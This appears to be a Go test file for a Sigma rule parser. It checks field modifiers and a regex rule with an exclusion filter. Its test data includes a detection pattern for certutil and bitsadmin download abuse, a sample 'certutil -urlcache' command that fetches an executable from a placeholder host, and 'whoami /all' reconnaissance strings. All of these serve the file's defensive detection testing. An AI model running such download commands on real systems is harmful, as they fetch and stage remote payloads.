package sigma

import "testing"

func TestModifiers(t *testing.T) {
	rule := `
title: Modifier checks
level: low
detection:
    sel:
        Image|startswith: 'C:\Temp\'
        CommandLine|contains|all:
            - 'whoami'
            - '/all'
        User|cased: 'Admin'
        ParentImage:
    condition: sel
`
	r, err := Parse([]byte(rule))
	if err != nil {
		t.Fatal(err)
	}
	ok := map[string]string{
		"Image":       `c:\temp\tool.exe`,
		"CommandLine": `tool.exe /all /user:Administrator whoami`,
		"User":        `Admin`,
	}
	if !r.Match(ok) {
		t.Error("expected modifiers to match")
	}
	wrongCase := map[string]string{
		"Image":       `c:\temp\tool.exe`,
		"CommandLine": `tool.exe /all whoami`,
		"User":        `admin`,
	}
	if r.Match(wrongCase) {
		t.Error("User|cased must not match different case")
	}
	missingAll := map[string]string{
		"Image":       `c:\temp\tool.exe`,
		"CommandLine": `tool.exe whoami`,
		"User":        `Admin`,
	}
	if r.Match(missingAll) {
		t.Error("contains|all requires every pattern")
	}
	withParent := map[string]string{
		"Image":       `c:\temp\tool.exe`,
		"CommandLine": `tool.exe /all whoami`,
		"User":        `Admin`,
		"ParentImage": `C:\Windows\explorer.exe`,
	}
	if r.Match(withParent) {
		t.Error("null field clause should require the field to be absent")
	}
}

func TestRegexAndNotCondition(t *testing.T) {
	rule := `
title: Regex check
level: medium
detection:
    sel:
        CommandLine|re: '(?i)(certutil|bitsadmin).*-urlcache'
    filter:
        User: 'CORP\admin'
    condition: sel and not filter
`
	r, err := Parse([]byte(rule))
	if err != nil {
		t.Fatal(err)
	}
	if !r.Match(map[string]string{"CommandLine": `CERTUTIL.exe -urlcache -f http://x/a.exe`, "User": "bob"}) {
		t.Error("regex should match")
	}
	if r.Match(map[string]string{"CommandLine": `certutil.exe -urlcache -f http://x/a.exe`, "User": `CORP\admin`}) {
		t.Error("not filter should suppress the match")
	}
}
